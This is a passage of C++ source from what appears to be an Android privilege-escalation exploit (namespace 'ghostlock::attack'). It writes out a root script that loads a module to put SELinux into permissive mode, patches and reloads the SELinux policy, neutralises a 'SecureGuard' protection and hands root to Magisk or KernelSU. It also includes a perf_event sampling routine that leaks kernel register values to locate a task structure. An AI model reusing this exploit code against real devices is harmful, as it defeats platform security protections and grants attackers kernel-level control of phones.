            "printf '' >\"$POLICY\" 2>/dev/null || {\n"
            "  echo '[!] cannot create policy dump' >>\"$LOG\"\n"
            "  finish_run policy-dump\n"
            "  exit 1\n"
            "}\n"
            "trap '[ -n \"$KMSG_DRAIN_PID\" ] && kill $KMSG_DRAIN_PID 2>/dev/null; [ -n \"$KMSG_LOG\" ] && rm -f \"$KMSG_LOG.new\" 2>/dev/null; umount -l /system/bin/lmkd 2>/dev/null; rm -f \"$POLICY\"; [ \"${DUMP_DONE:-0}\" = 1 ] || dump_debug' EXIT\n"
            "prepare_policy() {\n"
            "  cat /sys/fs/selinux/policy >\"$POLICY\" || return 1\n"
            "  HEADER=$(od -An -tx1 -N24 \"$POLICY\" | tr -d ' \\n')\n"
            "  case \"$HEADER\" in\n"
            "    8cff7cf9080000005345204c696e7578"
            "\?\?\?\?\?\?\?\?\?\?\?\?\?\?\?\?) ;;\n"
            "    *) echo '[!] invalid policy header'; return 1 ;;\n"
            "  esac\n"
            "  # Restore missing Android netlink flags: bits 30/31, byte 23.\n"
            "  CONFIG=$(od -An -tu1 -j23 -N1 \"$POLICY\") || return 1\n"
            "  [ -n \"$CONFIG\" ] || return 1\n"
            "  CONFIG=$(printf '\\\\0%%03o' \"$((CONFIG | 192))\" || return 1)\n"
            "  printf '%%b' \"$CONFIG\" | dd of=\"$POLICY\" bs=1 seek=23 count=1 conv=notrunc\n"
            "}\n"
            /* Memory headroom, measured not assumed (2026-11-29): the policy
             * load's order-4 kmalloc fails on a fragmented buddy, not on a
             * short free count. The prep is a RETRY lever, not a prologue: the
             * first attempt runs bare (it succeeds on every device measured;
             * the prep's sync + compact cost 11-30 s on the memory-heavy tcp
             * route, 2026-12-13), and only a failed load -- meaning the buddy
             * really is short of order-4 blocks -- runs mem_prep and redraws.
             * Record: external/port/fixup-memory-2026-11-29/README.md. */
            "mem_probe() {\n"
            "  mf=$(awk '/^MemFree:/{print $2}' /proc/meminfo 2>/dev/null)\n"
            "  ma=$(awk '/^MemAvailable:/{print $2}' /proc/meminfo 2>/dev/null)\n"
            "  mb=$(awk '/zone *Normal/{print \"o0=\" $5 \" o3=\" $8 \" o4=\" $9 \" o5=\" $10}' /proc/buddyinfo 2>/dev/null)\n"
            "  echo \"[*] mem: free_kb=${mf:-?} avail_kb=${ma:-?} normal=${mb:-?}\" >>\"$LOG\"\n"
            "}\n"
            "mem_prep() {\n"
            "  sync\n"
            "  echo 3 > /proc/sys/vm/drop_caches 2>/dev/null\n"
            "  echo 1 > /proc/sys/vm/compact_memory 2>/dev/null\n"
            "}\n"
            /* The module pipeline has no W1: load the bundled module before the
             * fixup, so the policy read/load below (and the Magisk patch) run
             * while the module holds the device permissive. On a W1 pipeline
             * MODULE_PATH is empty and this is a no-op. */
            "if [ -n \"$MODULE_PATH\" ]; then\n"
            "  echo \"[*] module: loading $MODULE_PATH\" >>\"$LOG\"\n"
            "  if insmod \"$MODULE_PATH\" >>\"$LOG\" 2>&1; then\n"
            "    echo '[+] module loaded' >>\"$LOG\"\n"
            "  else\n"
            "    echo '[!] module load failed' >>\"$LOG\"\n"
            "  fi\n"
            "  for i in $(seq 1 30); do\n"
            "    [ \"$(cat /sys/fs/selinux/enforce 2>/dev/null)\" = 0 ] && break\n"
            "    sleep 0.1\n"
            "  done\n"
            "  echo \"[*] enforce after module=$(cat /sys/fs/selinux/enforce 2>/dev/null)\" >>\"$LOG\"\n"
            "fi\n"
            /* SecureGuard neutralisation (plan §17,
             * docs/analysis/secureguard-patch-plan.md): the shared handoff core
             * defines sgpatch_load; call it early — before the policy fixup and
             * the handoff — so the whole post-root phase (including a user's
             * later `su` at the credential ioctl) runs against a patched guard.
             * The core's own call inside handoff_run is a no-op after this one.
             * Best-effort by decision (2026-11-29): log and continue. */
            "sgpatch_load\n"
            "mem_probe\n"
            "FIXUP_RC=1\n"
            "for i in $(seq 1 10); do\n"
            "  echo \"[*] fixup: attempt $i\" >>\"$LOG\"\n"
            "  if ! prepare_policy >>\"$LOG\" 2>&1; then\n"
            "    sleep 2\n"
            "    continue\n"
            "  fi\n"
            "  if [ \"$i\" -gt 1 ]; then\n"
            "    mem_prep\n"
            "    mem_probe\n"
            "  fi\n"
            "  BEFORE_POLICYLOAD=$(od -An -tu4 -j12 -N4 /sys/fs/selinux/status 2>/dev/null | tr -d ' ')\n"
            "  load_policy \"$POLICY\" >>\"$LOG\" 2>&1 &\n"
            "  LPID=$!\n"
            "  (sleep 8; kill -9 $LPID 2>/dev/null) &\n"
            "  SPID=$!\n"
            "  wait $LPID 2>/dev/null\n"
            "  FIXUP_RC=$?\n"
            "  kill $SPID 2>/dev/null\n"
            "  if [ \"$FIXUP_RC\" -eq 0 ]; then\n"
            "    AFTER_POLICYLOAD=$(od -An -tu4 -j12 -N4 /sys/fs/selinux/status 2>/dev/null | tr -d ' ')\n"
            "    echo \"[*] policyload before=$BEFORE_POLICYLOAD after=$AFTER_POLICYLOAD\" >>\"$LOG\"\n"
            "    echo \"[*] selinux status post-fix: $(selinux_status)\" >>\"$LOG\"\n"
            "    if [ -n \"$AFTER_POLICYLOAD\" ] && [ \"$AFTER_POLICYLOAD\" != \"$BEFORE_POLICYLOAD\" ]; then\n"
            "      break\n"
            "    fi\n"
            "    echo '[!] load_policy returned success without updating SELinux status' >>\"$LOG\"\n"
            "    FIXUP_RC=1\n"
            "  fi\n"
            "  echo \"[*] fixup: attempt $i end rc=$FIXUP_RC\" >>\"$LOG\"\n"
            "  sleep 2\n"
            "done\n"
            "echo \"[*] fixup loop done rc=$FIXUP_RC\" >>\"$LOG\"\n"
            /* Test hook: dirtyfrag.mode "failfixup" forces the failure branch so
             * the failure-exit enforcing restore and the stage's DFRC verdict
             * can be exercised on a device whose late-load would succeed. */
            "case \"$MODE_TEXT\" in *failfixup*) echo '[*] test: forcing fixup failure' >>\"$LOG\"; FIXUP_RC=1 ;; esac\n"
            "if [ \"$FIXUP_RC\" -ne 0 ]; then\n"
            "  echo \"[*] selinux status final: $(selinux_status)\" >>\"$LOG\"\n"
            "fi\n"
            "echo \"[*] policy fixup rc=$FIXUP_RC\" >>\"$LOG\"\n"
            /* The working copy is spent once the policy loaded: delete it here,
             * not only in the EXIT trap. Measured 2026-10-09: the trap runs in
             * only ~12 of 182 runs -- this shell is normally killed rather than
             * exited, so a trap-only delete leaks the 2 MB dump into the run's
             * debug folder on every run. A failed fixup keeps the file, which
             * is why it is worth having next to that run's other dumps. */
            "if [ \"$FIXUP_RC\" -eq 0 ]; then rm -f \"$POLICY\"; fi\n"
            /* The handoff core owns the attempts, the readiness contract and
             * the single restore. The wrapper supplies only what is its own:
             * the debug dump before the first attempt and the switch-module
             * unload before enforcing returns. */
            "handoff_pre_attempt() {\n"
            "  dump_debug\n"
            "  DUMP_DONE=1\n"
            "}\n"
            "handoff_before_restore() {\n"
            "  unload_switch_module\n"
            "}\n"
            "if [ \"$FIXUP_RC\" -eq 0 ]; then\n"
            /* The core dumps through the hook while still permissive, before
             * any manager's init can re-enforce and close the dump path. */
            "  handoff_run\n"
            "  HANDOFF_RC=$?\n"
            "  if [ \"$NO_INSTR\" -eq 0 ]; then\n"
            "    echo \"HANDOFF-DIAG rc=$HANDOFF_RC enforce=$(cat /sys/fs/selinux/enforce 2>/dev/null) kernelsu=$(grep -c '^kernelsu' /proc/modules 2>/dev/null) magiskd=$(pidof magiskd 2>/dev/null) log=$LOG\"\n"
            "    timeout 2 dmesg 2>/dev/null | command grep -i -E 'defex|kdp|rkp|kernelsu|magisk' | tail -n 15\n"
            "  fi\n"
            "  if [ \"$HANDOFF_RC\" -ne 0 ]; then exit 1; fi\n"
            "else\n"
            "  handoff_say '[!] SELinux fixup failed; restoring enforcing'\n"
            "  dump_debug\n"
            "  DUMP_DONE=1\n"
            "  finish_run fixup-failed\n"
            "  exit 1\n"
            "fi\n",
            (config::runtime_config_snapshot().debug_dir.c_str()));
        if (n < 0 || n >= static_cast<int32_t>(script.size())) {
            pr_warning("root script too long\n");
            return;
        }
        /* Shebang + the embedded core, then this route's prologue. */
        std::string out = head;
        out.append(script.data(), static_cast<size_t>(n));
        if (write(sfd.get(), out.data(), out.size()) != static_cast<ssize_t>(out.size())) {
            pr_warning("write root script failed errno=%d\n", errno);
        }
        sfd.reset();
        chmod((config::runtime_config_snapshot().root_script_path.c_str()), 0755);
        write_handoff_sidecar();
        pr_info("root script written path=%s bytes=%zu\n",
                (config::runtime_config_snapshot().root_script_path.c_str()), out.size());
    }

    /* Sample IPs and the direct-map task vote in one round. */
    PerfProbe perf_probe(void) {
        PerfProbe result;
        struct perf_event_attr pe{};
        pe.type = PERF_TYPE_SOFTWARE;
        pe.size = sizeof(pe);
        pe.config = PERF_COUNT_SW_CPU_CLOCK;
        pe.sample_period = 5000;
        pe.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
        pe.sample_regs_intr = (1ULL << 32) - 1;
        pe.disabled = 1;
        pe.exclude_user = 1;
        pe.exclude_hv = 1;
        pe.exclude_idle = 1;

        errno = 0;
        support::UniqueFd fd(static_cast<int32_t>(syscall(__NR_perf_event_open, &pe, 0, -1, -1, 0)));
        if (!fd.valid()) {
            pr_warning("perf_event_open failed errno=%d\n", errno);
            return result;
        }
        constexpr size_t kPerfPageSize = 4096;
        constexpr size_t kPerfDataPages = 32;
        constexpr size_t kPerfDataSize = kPerfPageSize * kPerfDataPages;
        const size_t msz = kPerfPageSize + kPerfDataSize;
        void *mapped = mmap(nullptr, msz, PROT_READ | PROT_WRITE, MAP_SHARED, fd.get(), 0);
        if (mapped == MAP_FAILED) {
            pr_warning("perf mmap failed errno=%d\n", errno);
            return result;
        }
        /* Declaration order keeps the original release order: munmap (buf) runs
         * before close (fd) when this scope exits. */
        support::MappedRegion buf(mapped, msz);
        ioctl(fd.get(), PERF_EVENT_IOC_ENABLE, 0);
        for (int32_t i = 0; i < 500000; i++) syscall(__NR_getpid);
        ioctl(fd.get(), PERF_EVENT_IOC_DISABLE, 0);
        auto *hdr = static_cast<struct perf_event_mmap_page *>(buf.data());
        const uint64_t head = hdr->data_head;
        std::atomic_thread_fence(std::memory_order_acquire);
        char *base = reinterpret_cast<char *>(buf.data()) + kPerfPageSize;
        uint64_t pos = hdr->data_tail;
        std::array<uintptr_t, 256> cands{};
        int32_t nc = 0;
        while (pos < head && nc < static_cast<int32_t>(cands.size())) {
            auto *ev = reinterpret_cast<struct perf_event_header *>(
                base + (pos % kPerfDataSize));
            if (ev->size == 0) break;
            if (ev->type == PERF_RECORD_SAMPLE) {
                char *p = reinterpret_cast<char *>(ev) + sizeof(*ev);
                /* PERF_SAMPLE_IP: the first field. The tag nibble replaces
                 * bits 56-59; 0xf restores the canonical kernel VA. */
                if (result.ip_count < static_cast<int32_t>(result.ips.size())) {
                    result.ips[static_cast<size_t>(result.ip_count++)] =
                        *reinterpret_cast<uint64_t *>(p) | (0x0fULL << 56);
                }
                p += 8; /* skip IP */
                uint64_t abi = *reinterpret_cast<uint64_t *>(p);
                p += 8;
                if (abi == 1 || abi == 2) {
                    uint64_t *regs = reinterpret_cast<uint64_t *>(p);
                    for (int32_t i = 0; i < 32 && nc < static_cast<int32_t>(cands.size()); i++) {
                        uint64_t v = regs[i];
                        /* the tag nibble replaces bits 56-59; 0xf restores the canonical VA */
                        v |= 0x0fULL << 56;
                        if (in_direct_map(v))
                            cands[static_cast<size_t>(nc++)] = v;
                    }
                }
            }
            pos += ev->size;
        }
        hdr->data_tail = head;
        if (!nc) return result;
        uintptr_t best = 0;
        int32_t best_cnt = 0;
        for (int32_t i = 0; i < nc; i++) {
            const auto at = cands[static_cast<size_t>(i)];
            const int32_t cnt = static_cast<int32_t>(
                std::count(cands.begin(), cands.begin() + nc, at));
            if (cnt > best_cnt) {
                best_cnt = cnt;
                best = at;
            }
        }
        pr_info("perf task: 0x%016zx (%d/%d votes)\n", best, best_cnt, nc);
        result.task = best;
        return result;
    }

    /* Find a task through perf sample records. */
    uintptr_t perf_find_task(void) {
        return perf_probe().task;
    }
} // namespace ghostlock::attack
